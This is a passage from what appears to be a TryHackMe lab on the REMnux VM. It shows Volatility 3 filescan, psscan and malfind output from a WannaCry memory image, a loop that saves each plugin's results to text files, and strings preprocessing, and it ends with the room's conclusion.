0x22e4490	\WINDOWS\Fonts\dosapp<span class="token punctuation">.</span>fon	112
0x22e4858	\WINDOWS\system32\vga64k<span class="token punctuation">.</span>dll	112
0x22e4a28	\WINDOWS\system32\vga256<span class="token punctuation">.</span>dll	112
0x22e4bf8	\WINDOWS\system32\framebuf<span class="token punctuation">.</span>dll	112
0x22e4e00	\WINDOWS\system32\vga<span class="token punctuation">.</span>dll	112
0x22e4f90	\WINDOWS\Fonts\vgafix<span class="token punctuation">.</span>fon	112
0x22e6560	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Solitaire<span class="token punctuation">.</span>lnk	112
0x22e67e8	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x22e7598	\WINDOWS\Fonts\vgaoem<span class="token punctuation">.</span>fon	112
0x22e8208	\WINDOWS\system32\lz32<span class="token punctuation">.</span>dll	112
0x22e89e8	\WINDOWS\system32\mycomput<span class="token punctuation">.</span>dll	112
0x22e8e00	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\desktop<span class="token punctuation">.</span>ini	112
0x22e8f90	\WINDOWS\system32\netrap<span class="token punctuation">.</span>dll	112
0x22e9228	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Entertainment\desktop<span class="token punctuation">.</span>ini	112
0x22e92e0	\WINDOWS\system32\ntshrui<span class="token punctuation">.</span>dll	112
0x22e94b8	\Documents and Settings\donny\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\CD Burning	112
0x22ea158	\WINDOWS\system32\duser<span class="token punctuation">.</span>dll	112
0x22ea310	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Internet Spades<span class="token punctuation">.</span>lnk	112
0x22eaa90	\WINDOWS\system32\linkinfo<span class="token punctuation">.</span>dll	112
0x22eac68	\Documents and Settings\All Users\Desktop	112
0x22eaf90	\WINDOWS\system32\mstask<span class="token punctuation">.</span>dll	112
0x22eb408	\browser	112
0x22eb4a8	\WINDOWS\Registration\R000000000007<span class="token punctuation">.</span>clb	112
0x22eb660	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Internet Reversi<span class="token punctuation">.</span>lnk	112
0x22eba78	\WINDOWS\system32\charmap<span class="token punctuation">.</span>exe	112
0x22ec358	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Pinball<span class="token punctuation">.</span>lnk	112
0x22ec718	\Intel\ivecuqmanpnirkt615\c<span class="token punctuation">.</span>wnry	112
0x22ecb80	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Communications\desktop<span class="token punctuation">.</span>ini	112
0x22ecf90	\WINDOWS\system32\drivers\dxg<span class="token punctuation">.</span>sys	112
0x22ed0a8	\WINDOWS\Fonts\vgasys<span class="token punctuation">.</span>fon	112
0x22ed530	\WINDOWS\system32\usp10<span class="token punctuation">.</span>dll	112
0x22ed9c0	\WINDOWS\system32\Restore\rstrui<span class="token punctuation">.</span>exe	112
0x22ee398	\WINDOWS\system32\osk<span class="token punctuation">.</span>exe	112
0x22ee620	\WINDOWS\system32\sxs<span class="token punctuation">.</span>dll	112
0x22ee9a8	\WINDOWS\system32\odbcad32<span class="token punctuation">.</span>exe	112
0x22eeec0	\WINDOWS\system32\lpk<span class="token punctuation">.</span>dll	112
0x22ef0c8	\WINDOWS\system32\FNTCACHE<span class="token punctuation">.</span>DAT	112
0x22ef3e0	\WINDOWS\system32\sorttbls<span class="token punctuation">.</span>nls	112
0x22ef8d8	\WINDOWS\system32\locale<span class="token punctuation">.</span>nls	112
0x22f04b0	\WINDOWS\system32\unicode<span class="token punctuation">.</span>nls	112
0x22f06f8	\Intel\ivecuqmanpnirkt615\msg\m_romanian<span class="token punctuation">.</span>wnry	112
0x22f0840	\WINDOWS\system32\riched32<span class="token punctuation">.</span>dll	112
0x22f08f8	\WINDOWS\AppPatch\AcAdProc<span class="token punctuation">.</span>dll	112
0x22f0b10	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\desktop<span class="token punctuation">.</span>ini	112
0x22f0d50	\WINDOWS\system32\winsrv<span class="token punctuation">.</span>dll	112
0x22f0f28	\WINDOWS\system32\spider<span class="token punctuation">.</span>exe	112
0x22f1390	\WINDOWS\system32\basesrv<span class="token punctuation">.</span>dll	112
0x22f1578	\WINDOWS\system32\csrsrv<span class="token punctuation">.</span>dll	112
0x22f18c8	\WINDOWS\system32\csrss<span class="token punctuation">.</span>exe	112
0x22f2028	\<span class="token variable">$Directory</span>	112
0x22f2258	\WINDOWS\system32\config\software	112
0x22f2490	\WINDOWS\system32\config\SECURITY<span class="token punctuation">.</span>LOG	112
0x22f2a38	\WINDOWS\system32	112
0x22f2b70	\WINDOWS\system32\kernel32<span class="token punctuation">.</span>dll	112
0x22f3028	\WINDOWS\system32\shimeng<span class="token punctuation">.</span>dll	112
0x22f3510	\<span class="token variable">$Directory</span>	112
0x22f3cb8	\WINDOWS\system32\msvcp60<span class="token punctuation">.</span>dll	112
0x22f3e58	\WINDOWS\system32\drivers\dxg<span class="token punctuation">.</span>sys	112
0x22f60f8	\WINDOWS\system32\lsasrv<span class="token punctuation">.</span>dll	112
0x22f66a0	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\Magnifier<span class="token punctuation">.</span>lnk	112
0x22f6738	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x22f6978	\WINDOWS\system32\imagehlp<span class="token punctuation">.</span>dll	112
0x22f6c98	\WINDOWS\system32\gdi32<span class="token punctuation">.</span>dll	112
0x2328270	\WINDOWS\system32\autochk<span class="token punctuation">.</span>exe	112
0x2328308	\<span class="token variable">$Directory</span>	112
0x23286e8	\<span class="token variable">$Mft</span>	112
0x23287f0	\<span class="token variable">$Directory</span>	112
0x2328888	\<span class="token variable">$Directory</span>	112
0x2328920	\WINDOWS\system32\ntdll<span class="token punctuation">.</span>dll	112
0x2328b20	\net\NtControlPipe3	112
0x2328bb8	\WINDOWS\ime\CHTIME\Applets	112
0x2329450	\WINDOWS\system32\cmd<span class="token punctuation">.</span>exe	112
0x2329638	\WINDOWS\system32\cmd<span class="token punctuation">.</span>exe	112
0x2329aa8	\<span class="token variable">$Directory</span>	112
0x2329f28	\WINDOWS\system32\ntvdm<span class="token punctuation">.</span>exe	112
0x232a1a0	\WINDOWS\system32\msvcrt<span class="token punctuation">.</span>dll	112
0x232a370	\<span class="token variable">$Directory</span>	112
0x232a530	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\7-Zip\7-Zip File Manager<span class="token punctuation">.</span>lnk	112
0x232a5c8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\Event Viewer<span class="token punctuation">.</span>lnk	112
0x232a820	\WINDOWS\system32\xpsp2res<span class="token punctuation">.</span>dll	112
0x232aa10	\Program Files\Windows NT\hypertrm<span class="token punctuation">.</span>exe	112
0x232acd0	\WINDOWS\system32\olecnv32<span class="token punctuation">.</span>dll	112
0x232b1d0	\<span class="token variable">$Directory</span>	112
0x232b5e8	\WINDOWS\system32\wininet<span class="token punctuation">.</span>dll	112
0x232b680	\WINDOWS\system32	112
0x232bb30	\WINDOWS\system32\config\default<span class="token punctuation">.</span>LOG	112
0x235c3c0	\WINDOWS\AppPatch\drvmain<span class="token punctuation">.</span>sdb	112
0x235cc80	\WINDOWS\system32\win32spl<span class="token punctuation">.</span>dll	112
0x235e950	\<span class="token variable">$BitMap</span>	112
0x235ede0	\WINDOWS\system32\secur32<span class="token punctuation">.</span>dll	112
0x235ee78	\WINDOWS\system32\shlwapi<span class="token punctuation">.</span>dll	112
0x235ef90	\<span class="token variable">$Directory</span>	112
0x23637d8	\WINDOWS\system32\mpr<span class="token punctuation">.</span>dll	112
0x23644e8	\<span class="token variable">$Directory</span>	112
0x2364a50	\WINDOWS\system32\wldap32<span class="token punctuation">.</span>dll	112
0x2364b60	\WINDOWS\system32\mpr<span class="token punctuation">.</span>dll	112
0x2364e98	\WINDOWS\system32\olesvr32<span class="token punctuation">.</span>dll	112
0x2365848	\WINDOWS\system32\win32k<span class="token punctuation">.</span>sys	112
0x2367640	\WINDOWS\system32\shell32<span class="token punctuation">.</span>dll	112
0x2368b98	\<span class="token variable">$Directory</span>	112
0x2368cc0	\WINDOWS\system32\oleaut32<span class="token punctuation">.</span>dll	112
0x2368f90	\net\NtControlPipe4	112
0x236d328	\WINDOWS\system32\userenv<span class="token punctuation">.</span>dll	112
0x236d660	\WINDOWS\system32\ole32<span class="token punctuation">.</span>dll	112
0x236d860	\<span class="token variable">$MftMirr</span>	112
0x236de80	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x236df90	\WINDOWS\system32\drivers\etc\hosts	112
0x236e1b8	\WINDOWS\system32\csrss<span class="token punctuation">.</span>exe	112
0x236e388	\<span class="token variable">$Directory</span>	112
0x236ef90	\WINDOWS\system32\wow32<span class="token punctuation">.</span>dll	112
0x23704f8	\<span class="token variable">$Directory</span>	112
0x2370888	\WINDOWS\system32\config\default	112
0x2370c00	\<span class="token variable">$Directory</span>	112
0x2370cd0	\WINDOWS\system32\urlmon<span class="token punctuation">.</span>dll	112
0x2370e78	\<span class="token variable">$Directory</span>	112
0x2370f90	\WINDOWS\system32\config\system<span class="token punctuation">.</span>LOG	112
0x23711d8	\WINDOWS\system32\wininet<span class="token punctuation">.</span>dll	112
0x23716e8	\<span class="token variable">$Directory</span>	112
0x2371820	\WINDOWS\system32\url<span class="token punctuation">.</span>dll	112
0x2371bb8	\WINDOWS\system32\csrsrv<span class="token punctuation">.</span>dll	112
0x2371cd0	\WINDOWS\system32	112
0x2371e10	\WINDOWS\system32\comdlg32<span class="token punctuation">.</span>dll	112
0x23728b0	\Program Files\Movie Maker\moviemk<span class="token punctuation">.</span>exe	112
0x2372f90	\<span class="token variable">$Directory</span>	112
0x2373438	\WINDOWS\system32\comdlg32<span class="token punctuation">.</span>dll	112
0x2373550	\WINDOWS\system32\advapi32<span class="token punctuation">.</span>dll	112
0x2373618	\WINDOWS\system32\sfcfiles<span class="token punctuation">.</span>dll	112
0x2373708	\WINDOWS\system32\lpk<span class="token punctuation">.</span>dll	112
0x2373e90	\WINDOWS\system32\ole32<span class="token punctuation">.</span>dll	112
0x2373f28	\WINDOWS\system32\ntdll<span class="token punctuation">.</span>dll	112
0x23753b0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x23756b0	\WINDOWS	112
0x2375d30	\WINDOWS\system32\stobject<span class="token punctuation">.</span>dll	112
0x2377078	\WINDOWS\system32\version<span class="token punctuation">.</span>dll	112
0x2377298	\<span class="token variable">$Directory</span>	112
0x23774e0	\WINDOWS\system32\iertutil<span class="token punctuation">.</span>dll	112
0x2377608	\WINDOWS\system32\gdi32<span class="token punctuation">.</span>dll	112
0x2377770	\WINDOWS\system32\msvcrt<span class="token punctuation">.</span>dll	112
0x2377870	\WINDOWS\system32\user32<span class="token punctuation">.</span>dll	112
0x2388178	\WINDOWS\system32\wuaucpl<span class="token punctuation">.</span>cpl	112
0x2388488	\<span class="token variable">$Directory</span>	112
0x2388578	\WINDOWS\system32\userenv<span class="token punctuation">.</span>dll	112
0x2388748	\<span class="token variable">$Directory</span>	112
0x2388918	\<span class="token variable">$Mft</span>	112
0x2389168	\<span class="token variable">$Directory</span>	112
0x2389288	\WINDOWS\system32\urlmon<span class="token punctuation">.</span>dll	112
0x23895b0	\<span class="token variable">$Directory</span>	112
0x2389f90	\<span class="token variable">$Directory</span>	112
0x238a0b8	\WINDOWS\system32\comctl32<span class="token punctuation">.</span>dll	112
0x238a150	\<span class="token variable">$Directory</span>	112
0x238ac88	\WINDOWS\system32\ieframe<span class="token punctuation">.</span>dll	112
0x238ae58	\<span class="token variable">$Directory</span>	112
0x238b440	\WINDOWS\system32\shlwapi<span class="token punctuation">.</span>dll	112
0x238b4d8	\WINDOWS\system32\wldap32<span class="token punctuation">.</span>dll	112
0x2390178	\WINDOWS\system32\rpcrt4<span class="token punctuation">.</span>dll	112
0x23903b0	\WINDOWS\system32\apphelp<span class="token punctuation">.</span>dll	112
0x23904b0	\WINDOWS\system32\kernel32<span class="token punctuation">.</span>dll	112
0x23906a8	\<span class="token variable">$Directory</span>	112
0x2391d30	\WINDOWS\system32\smss<span class="token punctuation">.</span>exe	112
0x2392238	\<span class="token variable">$Directory</span>	112
0x2392618	\Program Files\Windows NT\Pinball\PINBALL<span class="token punctuation">.</span>EXE	112
0x23927a0	\WINDOWS\system32\mobsync<span class="token punctuation">.</span>exe	112
0x2392870	\Program Files\7-Zip\7zFM<span class="token punctuation">.</span>exe	112
0x2393370	\WINDOWS\system32\rpcrt4<span class="token punctuation">.</span>dll	112
0x2393518	\<span class="token variable">$Directory</span>	112
0x2393d38	\WINDOWS\SoftwareDistribution\DataStore\Logs\tmp<span class="token punctuation">.</span>edb	112
0x23941a8	\WINDOWS\system32\usp10<span class="token punctuation">.</span>dll	112
0x2394c48	\<span class="token variable">$Directory</span>	112
0x23952a8	\WINDOWS\system32\iertutil<span class="token punctuation">.</span>dll	112
0x23954b8	\WINDOWS\system32\olecli32<span class="token punctuation">.</span>dll	112
0x23956a8	\WINDOWS\system32\version<span class="token punctuation">.</span>dll	112
0x2395830	\WINDOWS\system32\config\AppEvent<span class="token punctuation">.</span>Evt	112
0x2395bc0	\WINDOWS\system32\user32<span class="token punctuation">.</span>dll	112
0x2395f90	\WINDOWS\system32\olethk32<span class="token punctuation">.</span>dll	112
0x239a3d0	\<span class="token variable">$Directory</span>	112
0x239b410	\WINDOWS\system32\comctl32<span class="token punctuation">.</span>dll	112
0x239b5c0	\<span class="token variable">$Directory</span>	112
0x239b6d0	\<span class="token variable">$Directory</span>	112
0x239b928	\WINDOWS\system32\config\SAM<span class="token punctuation">.</span>LOG	112
0x239bb80	\WINDOWS\system32\config\SAM	112
0x239c690	\WINDOWS\system32\sfcfiles<span class="token punctuation">.</span>dll	112
0x239c790	\<span class="token variable">$Directory</span>	112
0x239f478	\WINDOWS\system32\dfrgres<span class="token punctuation">.</span>dll	112
0x239f6d0	\Documents and Settings\donny\Desktop	112
0x239f928	\Documents and Settings\donny\PrintHood	112
0x239fb80	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x239fc78	\<span class="token variable">$Directory</span>	112
0x239ff28	\WINDOWS\system32	112
0x23a0238	\WINDOWS\system32\tourstart<span class="token punctuation">.</span>exe	112
0x23a0370	\WINDOWS\hh<span class="token punctuation">.</span>exe	112
0x23a0788	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Microsoft Update<span class="token punctuation">.</span>lnk	112
0x23a0820	\WINDOWS\system32\msxml3<span class="token punctuation">.</span>dll	112
0x23a0cd0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x23a1aa0	\Program Files\MSN Gaming Zone\Windows\shvlzm<span class="token punctuation">.</span>exe	112
0x23a1c28	\Documents and Settings\donny\Desktop\PIL-1<span class="token punctuation">.</span>1<span class="token punctuation">.</span>7<span class="token punctuation">.</span>win32-py2<span class="token punctuation">.</span>7<span class="token punctuation">.</span>exe	112
0x23a2330	\WINDOWS\system32\sol<span class="token punctuation">.</span>exe	112
0x23a2aa0	\WINDOWS\system32\usmt\migwiz<span class="token punctuation">.</span>exe	112
0x23a2bc0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\Component Services<span class="token punctuation">.</span>lnk	112
0x23a2c90	\Program Files\Windows NT\Accessories\wordpad<span class="token punctuation">.</span>exe	112
0x23a72f8	\<span class="token variable">$Directory</span>	112
0x23a7458	\WINDOWS\system32\ieframe<span class="token punctuation">.</span>dll	112
0x23a7558	\WINDOWS\system32\advapi32<span class="token punctuation">.</span>dll	112
0x23aa0c0	\WINDOWS\system32\autochk<span class="token punctuation">.</span>exe	112
0x23aa360	\WINDOWS\system32\basesrv<span class="token punctuation">.</span>dll	112
0x23aa668	\WINDOWS\system32\winsrv<span class="token punctuation">.</span>dll	112
0x23aac88	\WINDOWS\system32\apphelp<span class="token punctuation">.</span>dll	112
0x23aadc0	\<span class="token variable">$Directory</span>	112
0x23aae58	\WINDOWS\system32\normaliz<span class="token punctuation">.</span>dll	112
0x23cd490	\WINDOWS\system32\mlang<span class="token punctuation">.</span>dll	112
0x23ce268	\WINDOWS\system32\normaliz<span class="token punctuation">.</span>dll	112
0x23ce300	\<span class="token variable">$Directory</span>	112
0x23ce698	\WINDOWS\system32\imagehlp<span class="token punctuation">.</span>dll	112
0x23ceb60	\<span class="token variable">$LogFile</span>	112
0x23cec88	\<span class="token variable">$Directory</span>	112
0x23ced58	\WINDOWS\system32\oleaut32<span class="token punctuation">.</span>dll	112
0x23cee58	\WINDOWS\system32\secur32<span class="token punctuation">.</span>dll	112
0x23cef90	\<span class="token variable">$Directory</span>	112
0x23eb8e8	\<span class="token punctuation">{</span>9B365890-165F-11D0-A195-0020AFD156E4<span class="token punctuation">}</span>	112</code></pre></div></div></details><br/><h3><span>DllList</span></h3><p>This plugin lists the loaded modules in a particular Windows memory image. Due to a text limitation, this one won't have a View Results icon.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>dlllist<span class="token punctuation">.</span>DllList
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><br/><h3><span>PsScan</span></h3><p>This plugin is used to scan for processes present in a particular Windows memory image.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>psscan<span class="token punctuation">.</span>PsScan
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><details><summary><b>View Results</b></summary><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">PID	PPID	ImageFileName	Offset<span class="token punctuation">(</span>V<span class="token punctuation">)</span>	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime	File output
860	1940	taskdl<span class="token punctuation">.</span>exe	0x1f4daf0	0	<span class="token operator">-</span>	0	False	2017-05-12 21:26:23<span class="token punctuation">.</span>000000 	2017-05-12 21:26:23<span class="token punctuation">.</span>000000 	Disabled
536	1940	taskse<span class="token punctuation">.</span>exe	0x1f53d18	0	<span class="token operator">-</span>	0	False	2017-05-12 21:26:22<span class="token punctuation">.</span>000000 	2017-05-12 21:26:23<span class="token punctuation">.</span>000000 	Disabled
424	1940	@WanaDecryptor@	0x1f69b50	0	<span class="token operator">-</span>	0	False	2017-05-12 21:25:52<span class="token punctuation">.</span>000000 	2017-05-12 21:25:53<span class="token punctuation">.</span>000000 	Disabled
1768	1024	wuauclt<span class="token punctuation">.</span>exe	0x1f747c0	7	132	0	False	2017-05-12 21:22:52<span class="token punctuation">.</span>000000 	N/A	Disabled
576	1940	@WanaDecryptor@	0x1f8ba58	0	<span class="token operator">-</span>	0	False	2017-05-12 21:26:22<span class="token punctuation">.</span>000000 	2017-05-12 21:26:23<span class="token punctuation">.</span>000000 	Disabled
260	664	svchost<span class="token punctuation">.</span>exe	0x1fb95d8	5	105	0	False	2017-05-12 21:22:18<span class="token punctuation">.</span>000000 	N/A	Disabled
740	1940	@WanaDecryptor@	0x1fde308	2	70	0	False	2017-05-12 21:22:22<span class="token punctuation">.</span>000000 	N/A	Disabled
1168	1024	wscntfy<span class="token punctuation">.</span>exe	0x1fea8a0	1	37	0	False	2017-05-12 21:22:56<span class="token punctuation">.</span>000000 	N/A	Disabled
544	664	alg<span class="token punctuation">.</span>exe	0x2010020	6	101	0	False	2017-05-12 21:22:55<span class="token punctuation">.</span>000000 	N/A	Disabled
1084	664	svchost<span class="token punctuation">.</span>exe	0x203b7a8	6	72	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A	Disabled
596	348	csrss<span class="token punctuation">.</span>exe	0x2161da0	12	352	0	False	2017-05-12 21:22:00<span class="token punctuation">.</span>000000 	N/A	Disabled
348	4	smss<span class="token punctuation">.</span>exe	0x2169020	3	19	N/A	False	2017-05-12 21:21:55<span class="token punctuation">.</span>000000 	N/A	Disabled
620	348	winlogon<span class="token punctuation">.</span>exe	0x216e020	23	536	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A	Disabled
676	620	lsass<span class="token punctuation">.</span>exe	0x2191658	23	353	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A	Disabled
664	620	services<span class="token punctuation">.</span>exe	0x21937f0	15	265	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A	Disabled
1024	664	svchost<span class="token punctuation">.</span>exe	0x21af7e8	79	1366	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A	Disabled
904	664	svchost<span class="token punctuation">.</span>exe	0x21b5230	9	227	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A	Disabled
1152	664	svchost<span class="token punctuation">.</span>exe	0x21bea78	10	173	0	False	2017-05-12 21:22:06<span class="token punctuation">.</span>000000 	N/A	Disabled
1636	1608	explorer<span class="token punctuation">.</span>exe	0x21d9da0	11	331	0	False	2017-05-12 21:22:10<span class="token punctuation">.</span>000000 	N/A	Disabled
1484	664	spoolsv<span class="token punctuation">.</span>exe	0x21e2da0	14	124	0	False	2017-05-12 21:22:09<span class="token punctuation">.</span>000000 	N/A	Disabled
1940	1636	tasksche<span class="token punctuation">.</span>exe	0x2218da0	7	51	0	False	2017-05-12 21:22:14<span class="token punctuation">.</span>000000 	N/A	Disabled
836	664	svchost<span class="token punctuation">.</span>exe	0x221a2c0	19	211	0	False	2017-05-12 21:22:02<span class="token punctuation">.</span>000000 	N/A	Disabled
1956	1636	ctfmon<span class="token punctuation">.</span>exe	0x2231da0	1	86	0	False	2017-05-12 21:22:14<span class="token punctuation">.</span>000000 	N/A	Disabled
4	0	System	0x23c8830	51	244	N/A	False	N/A	N/A	Disabled</code></pre></div></div></details><br/><h3><span>Malfind</span></h3>
This plugin is used to lists process memory ranges that potentially contain injected code. There won't be any View Results icon for this one due to text limitation.<p></p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>malfind<span class="token punctuation">.</span>Malfind
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><br/><p>For more information regarding other plugins, you may check this <a href="https://volatility3.readthedocs.io/en/stable/volatility3.plugins.html">link</a>.</p><p>Now, you have the plugins running individually and seeing the result. What you will do now is process this in bulk. Remember, one of the investigative practices involves preprocessing evidence and saving the results to text files, right? The question is how?</p><p>The answer? Do a loop statement! See the command below.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ <span class="token keyword">for</span> plugin in windows<span class="token punctuation">.</span>malfind<span class="token punctuation">.</span>Malfind windows<span class="token punctuation">.</span>psscan<span class="token punctuation">.</span>PsScan windows<span class="token punctuation">.</span>pstree<span class="token punctuation">.</span>PsTree windows<span class="token punctuation">.</span>pslist<span class="token punctuation">.</span>PsList windows<span class="token punctuation">.</span>cmdline<span class="token punctuation">.</span>CmdLine windows<span class="token punctuation">.</span>filescan<span class="token punctuation">.</span>FileScan windows<span class="token punctuation">.</span>dlllist<span class="token punctuation">.</span>DllList<span class="token punctuation">;</span><span class="token keyword">do</span> vol3 <span class="token operator">-</span>q <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem <span class="token variable">$plugin</span> &gt; wcry<span class="token punctuation">.</span><span class="token variable">$plugin</span><span class="token punctuation">.</span>txt<span class="token punctuation">;</span> done</code></pre></div></div><p>Let’s break this command down, shall we?</p><ul><li>We created a variable named <code>$plugin</code> with values of each volatility plugin</li><li>Then ran vol3 parameters <code>-q</code>, which means quiet mode or does not show the progress in the terminal</li><li>And <code>-f,</code> which means read from the memory capture.</li><li>The <code>plugin &gt; wcry.plugin.done;</code> means run volatility with the plugins and output it to a file with wcry at the beginning of the text, followed by the name of the plugins and with an extension of <code>.txt</code>. Repeat until the value of variable $plugin is used.</li></ul><p>After running the command, you won't see any output from the terminal; you'll see files within the same directory where you ran the command.</p><p><img alt="This image shows the desired output of running the command from the instructions. You should be able to see seven text files generated from running the loop statement" src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727001460357.png"/></p><br/><h3><span>Preprocessing With Strings</span></h3><p>Next, we will preprocess the memory image with the Linux strings utility. We will extract the <b>ASCII</b>, 16-bit <b>little-endian</b>, and 16-bit <b>big-endian</b> strings. See the command below.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ strings wcry<span class="token punctuation">.</span>mem &gt; wcry<span class="token punctuation">.</span>strings<span class="token punctuation">.</span>ascii<span class="token punctuation">.</span>txt
root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ strings <span class="token operator">-</span>e l  wcry<span class="token punctuation">.</span>mem &gt; wcry<span class="token punctuation">.</span>strings<span class="token punctuation">.</span>unicode_little_endian<span class="token punctuation">.</span>txt
root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ strings <span class="token operator">-</span>e b  wcry<span class="token punctuation">.</span>mem &gt; wcry<span class="token punctuation">.</span>strings<span class="token punctuation">.</span>unicode_big_endian<span class="token punctuation">.</span>txt</code></pre></div></div><p>The strings command extracts printable ASCII text. The <code>-e l</code> option tells strings to extract 16-bit little endian strings. The <code>-e b</code> option tells strings to extract 16-bit big endian strings. All three string formats can provide useful information about the system under investigation.</p><p>You should have the same output below.</p><p><img alt="This image shows the desired output when you run the command as per instructions. You should have at least three text files generated from running the command." src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727002235999.png"/></p><p>Now, this is ready for analysis, but remember, our goal here in this task is to preprocess the evidence so that any analyst who will investigate this can expedite searches and analysis.</p></div>

## Conclusion

<div><p><span>In this room, we had a hands-on introduction to the REMnux VM, where we could use tools like </span><b>oledump.py</b><span> for file analysis. We also created a fake network using </span><b>INetSim </b><span>and preprocessed a memory capture using</span><b> volatility and strings</b><span>. </span><b>All of these tools are included just inside the REMNux VM!</b><span> Still, we haven't used many of its tools yet, as we could create different rooms for each to learn and become familiar with it.</span><br/></p><p>On a side note, REMnux Distro mainly focuses on analyses of potentially malicious programs, documents or files, memory, and similar objects. </p></div>
